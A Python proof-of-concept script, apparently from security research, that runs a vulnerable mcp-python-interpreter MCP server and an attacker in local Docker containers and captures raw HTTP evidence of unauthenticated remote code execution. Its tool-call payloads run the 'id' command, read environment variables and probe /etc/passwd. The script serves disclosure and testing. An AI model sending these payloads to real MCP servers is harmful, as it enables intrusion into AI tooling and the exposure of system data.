#!/usr/bin/env python3
"""
Capture raw HTTP request/response pairs from the mcp-python-interpreter RCE PoC.

Runs the target MCP server and attacker in separate Docker containers,
makes the 5 HTTP calls (initialize, tools/list, RCE, env disclosure, file read),
and writes each raw request and response to individual files in the evidence dir.

Output files:
  evidence/http_request_NN_<label>.txt
  evidence/http_response_NN_<label>.txt

Prerequisites: Docker, python3
"""

import json
import os
import shlex
import subprocess
import sys
import time

TARGET_IMAGE = "python:3.12-slim"
ATTACKER_IMAGE = "python:3.12-slim"
TARGET_PORT = 8000
TARGET_CONTAINER = "mcp-evidence-target"
ATTACKER_CONTAINER = "mcp-evidence-attacker"
NETWORK = "mcp-evidence-net"
YZFLY_REPO = os.environ.get("YZFLY_REPO",
    "/home/teycir/ResearchAIRedTeam/tier1_code_exec/yzfly-mcp-python-interpreter")
MCP_SDK_VERSION = "1.28.1"
EVIDENCE_DIR = os.path.dirname(os.path.abspath(__file__))
HOST_HEADER = "127.0.0.1:8000"


def run_list(cmd_list):
    result = subprocess.run(cmd_list, capture_output=True, text=True)
    return result.returncode, result.stdout.strip(), result.stderr.strip()


def run(cmd):
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return result.returncode, result.stdout.strip(), result.stderr.strip()


def docker_run(image, name, command, network=None, ports=None, environment=None,
               volumes=None, detach=True, remove=True):
    cmd = ["docker", "run"]
    if remove:
        cmd.append("--rm")
    if detach:
        cmd.append("-d")
    if name:
        cmd.extend(["--name", name])
    if network:
        cmd.extend(["--network", network])
    if ports:
        for p in ports:
            cmd.extend(["-p", p])
    if environment:
        for k, v in environment.items():
            cmd.extend(["-e", f"{k}={v}"])
    if volumes:
        for v in volumes:
            cmd.extend(["-v", v])
    cmd.extend([image, "sh", "-c", shlex.quote(command)])
    return run_list(cmd)


def docker_exec(name, command):
    rc, out, err = run_list(["docker", "exec", name, "sh", "-c", command])
    return rc, out.strip(), err.strip()


def docker_stop(name):
    run(f"docker rm -f {name} 2>/dev/null || true")


def get_container_ip(container, network):
    rc, out, err = run_list([
        "docker", "network", "inspect", network,
        "--format", "{{range .Containers}}{{if eq .Name \"" + container + "\"}}{{.IPv4Address}}{{end}}{{end}}"
    ])
    if out and out.strip():
        return out.strip().split("/")[0]
    # Fallback: hostname -I inside container
    rc, out, err = docker_exec(container, "hostname -I | awk '{print $1}'")
    if rc == 0 and out.strip():
        return out.strip().split()[0]
    return ""


def wait_for_port(container, port, max_wait=300):
    """Wait up to max_wait seconds for the container to listen on port."""
    start = time.time()
    interval = 3
    while time.time() - start < max_wait:
        rc, out, err = docker_exec(
            container,
            f'python3 -c "import socket; s=socket.socket(); s.settimeout(2); s.connect((\\"0.0.0.0\\", {port})); s.close()" 2>/dev/null || true',
        )
        if rc == 0:
            elapsed = int(time.time() - start)
            print(f"    Port {port} open after {elapsed}s")
            return True
        time.sleep(interval)
    print(f"    Port {port} NOT open after {max_wait}s")
    return False


def http_post(target_base, body_dict, headers=None, timeout=10):
    payload = json.dumps(body_dict).encode("utf-8")
    req_headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "Host": HOST_HEADER,
    }
    if headers:
        req_headers.update(headers)

    request_lines = ["POST /mcp HTTP/1.1"]
    for k, v in req_headers.items():
        request_lines.append(f"{k}: {v}")
    request_lines.append(f"Content-Length: {len(payload)}")
    request_lines.append("")
    request_lines.append(payload.decode("utf-8"))
    raw_request = "\n".join(request_lines)

    body_json = json.dumps(body_dict)
    headers_json = json.dumps(req_headers)

    cmd = f'''python3 -c "
import urllib.request, json
target = {json.dumps(target_base)}
payload = {body_json}
data = json.dumps(payload).encode()
req_headers = {headers_json}
req = urllib.request.Request(target, data=data, headers=req_headers, method='POST')
try:
    with urllib.request.urlopen(req, timeout={timeout}) as resp:
        body = resp.read().decode()
        print('HTTP_STATUS:' + str(resp.status))
        print('SESSION_ID:' + str(resp.headers.get('Mcp-Session-Id', 'none')))
        print('---HEADERS---')
        for k, v in resp.headers.items():
            print(k + ': ' + str(v))
        print('---BODY---')
        print(body)
except Exception as e:
    print('HTTP_STATUS:ERROR')
    print('ERROR:' + str(e))
"'''

    rc, out, err = docker_exec(ATTACKER_CONTAINER, cmd)

    http_status = None
    session_id = None
    resp_headers = {}
    resp_body = []
    in_headers = False
    in_body = False

    for line in out.split("\n"):
        if line == "---HEADERS---":
            in_headers = True
            in_body = False
            continue
        if line == "---BODY---":
            in_headers = False
            in_body = True
            continue
        if line.startswith("HTTP_STATUS:"):
            http_status = line.split(":", 1)[1].strip()
            continue
        if line.startswith("SESSION_ID:"):
            session_id = line.split(":", 1)[1].strip()
            continue
        if in_headers and ": " in line:
            k, v = line.split(": ", 1)
            resp_headers[k] = v
            continue
        if in_body:
            resp_body.append(line)

    raw_response = f"HTTP/1.1 {http_status or 'UNKNOWN'}\n"
    for k, v in resp_headers.items():
        raw_response += f"{k}: {v}\n"
    if session_id and session_id != "none":
        raw_response += f"Mcp-Session-Id: {session_id}\n"
    raw_response += "\n"
    raw_response += "\n".join(resp_body)

    return raw_request, raw_response, http_status, session_id


def save_pair(num, label, raw_request, raw_response):
    req_file = os.path.join(EVIDENCE_DIR, f"http_request_{num:02d}_{label}.txt")
    resp_file = os.path.join(EVIDENCE_DIR, f"http_response_{num:02d}_{label}.txt")
    with open(req_file, "w") as f:
        f.write(raw_request)
    with open(resp_file, "w") as f:
        f.write(raw_response)
    print(f"    Saved: {req_file}")
    print(f"    Saved: {resp_file}")


def main():
    print("=" * 72)
    print("CAPTURE RAW HTTP TRAFFIC — mcp-python-interpreter RCE over HTTP")
    print("=" * 72)
    print(f"Evidence dir: {EVIDENCE_DIR}")
    print()

    if not os.path.isdir(YZFLY_REPO):
        print(f"FAILED: upstream repo not found at {YZFLY_REPO}")
        return 1
    print(f"Upstream repo found: {YZFLY_REPO}")

    print("\nCreating Docker network...")
    run(f"docker network create {NETWORK} 2>/dev/null || true")
    print(f"Network {NETWORK} ready")

    print(f"\nStarting target container on 0.0.0.0:{TARGET_PORT}...")
    docker_stop(TARGET_CONTAINER)
    env = {
        "MCP_TRANSPORT": "streamable-http",
        "MCP_HOST": "0.0.0.0",
        "MCP_PORT": str(TARGET_PORT),
        "MCP_JSON_RESPONSE": "1",
        "PYTHONPATH": "/app",
    }
    rc, cid, err = docker_run(
        TARGET_IMAGE, TARGET_CONTAINER,
        f'pip install "mcp=={MCP_SDK_VERSION}" -q && cd /app && python3 -m mcp_python_interpreter.main',
        network=NETWORK,
        ports=[f"{TARGET_PORT}:{TARGET_PORT}"],
        environment=env,
        volumes=[f"{YZFLY_REPO}:/app:ro"],
    )
    if rc != 0:
        print(f"FAILED to start target: {err}")
        return 1

    if not wait_for_port(TARGET_CONTAINER, TARGET_PORT, max_wait=300):
        print("FAILED: target container did not become ready")
        docker_exec(TARGET_CONTAINER, "tail -20 /tmp/nofile 2>/dev/null || true")
        return 1

    target_ip = get_container_ip(TARGET_CONTAINER, NETWORK)
    if not target_ip:
        print("FAILED: could not determine target IP")
        return 1
    print(f"Target container listening on 0.0.0.0:{TARGET_PORT}")
    print(f"Target IP on {NETWORK}: {target_ip}")

    print(f"\nStarting attacker container...")
    docker_stop(ATTACKER_CONTAINER)
    rc, aid, err = docker_run(
        ATTACKER_IMAGE, ATTACKER_CONTAINER,
        f'pip install "mcp=={MCP_SDK_VERSION}" -q && python3 -c "import time; time.sleep(3600)"',
        network=NETWORK,
    )
    if rc != 0:
        print(f"FAILED to start attacker: {err}")
        return 1

    target_base = f"http://{target_ip}:{TARGET_PORT}/mcp"

    print("\nVerifying attacker can reach target...")
    reachable = False
    for _ in range(60):
        req, resp, status, sid = http_post(
            target_base,
            {"jsonrpc": "2.0", "id": 1, "method": "initialize",
             "params": {"protocolVersion": "2024-11-05", "capabilities": {},
                        "clientInfo": {"name": "probe", "version": "1"}}},
            timeout=5,
        )
        if status == "200":
            reachable = True
            break
        time.sleep(2)

    if not reachable:
        print("FAILED: attacker cannot reach target")
        return 1
    print(f"Attacker can reach target at {target_ip}:{TARGET_PORT}")

    print("\nMaking MCP calls and capturing raw HTTP traffic...")
    session_id = None

    # Call 1: Initialize
    print("\n[1] MCP initialize...")
    req, resp, status, sid = http_post(
        target_base,
        {"jsonrpc": "2.0", "id": 1, "method": "initialize",
         "params": {"protocolVersion": "2024-11-05", "capabilities": {},
                    "clientInfo": {"name": "remote-attacker", "version": "1"}}},
        timeout=10,
    )
    session_id = sid if sid and sid != "none" else None
    save_pair(1, "initialize", req, resp)
    if status == "200":
        print(f"  PASS: HTTP 200, Session ID: {session_id or 'none'}")
    else:
        print(f"  FAIL: HTTP {status}")

    # Call 2: Tools list
    print("\n[2] Tools list...")
    req, resp, status, _ = http_post(
        target_base,
        {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
        headers={"Mcp-Session-Id": session_id} if session_id else None,
        timeout=10,
    )
    save_pair(2, "tools_list", req, resp)
    if status == "200":
        print("  PASS: HTTP 200")
    else:
        print(f"  FAIL: HTTP {status}")

    # Call 3: RCE
    print("\n[3] Remote code execution...")
    req, resp, status, _ = http_post(
        target_base,
        {"jsonrpc": "2.0", "id": 3, "method": "tools/call",
         "params": {"name": "run_python_code",
                    "arguments": {"code": "__import__('subprocess').check_output(['id']).decode().strip()",
                                  "execution_mode": "inline"}}},
        headers={"Mcp-Session-Id": session_id} if session_id else None,
        timeout=10,
    )
    save_pair(3, "rce", req, resp)
    if status == "200" and "uid=" in resp:
        print("  PASS: RCE successful")
    else:
        print(f"  FAIL: HTTP {status}")

    # Call 4: Environment disclosure
    print("\n[4] Environment disclosure...")
    req, resp, status, _ = http_post(
        target_base,
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call",
         "params": {"name": "run_python_code",
                    "arguments": {"code": "__import__('os').environ.get('HOME','')+'||'+__import__('os').environ.get('USER','')+'||'+__import__('os').environ.get('PATH','')[:40]",
                                  "execution_mode": "inline"}}},
        headers={"Mcp-Session-Id": session_id} if session_id else None,
        timeout=10,
    )
    save_pair(4, "env_disclosure", req, resp)
    if status == "200":
        print("  PASS: HTTP 200")
    else:
        print(f"  FAIL: HTTP {status}")

    # Call 5: File read /etc/passwd
    print("\n[5] File read /etc/passwd...")
    req, resp, status, _ = http_post(
        target_base,
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call",
         "params": {"name": "run_python_code",
                    "arguments": {"code": "import os; p='/etc/passwd'; print('exists=%s,readable=%s,size=%s' % (os.path.exists(p), os.access(p, os.R_OK), os.path.getsize(p) if os.path.exists(p) else None))",
                                  "execution_mode": "inline"}}},
        headers={"Mcp-Session-Id": session_id} if session_id else None,
        timeout=10,
    )
    save_pair(5, "file_read", req, resp)
    if status == "200" and "exists=True" in resp and "readable=True" in resp:
        print("  PASS: File readable")
    else:
        print(f"  FAIL: HTTP {status}")

    # Cleanup
    print("\nCleaning up containers and network...")
    docker_stop(TARGET_CONTAINER)
    docker_stop(ATTACKER_CONTAINER)
    run(f"docker network rm {NETWORK} 2>/dev/null || true")

    print("\n" + "=" * 72)
    print("CAPTURE COMPLETE")
    print("=" * 72)
    print(f"Evidence files in: {EVIDENCE_DIR}/")
    return 0


if __name__ == "__main__":
    sys.exit(main())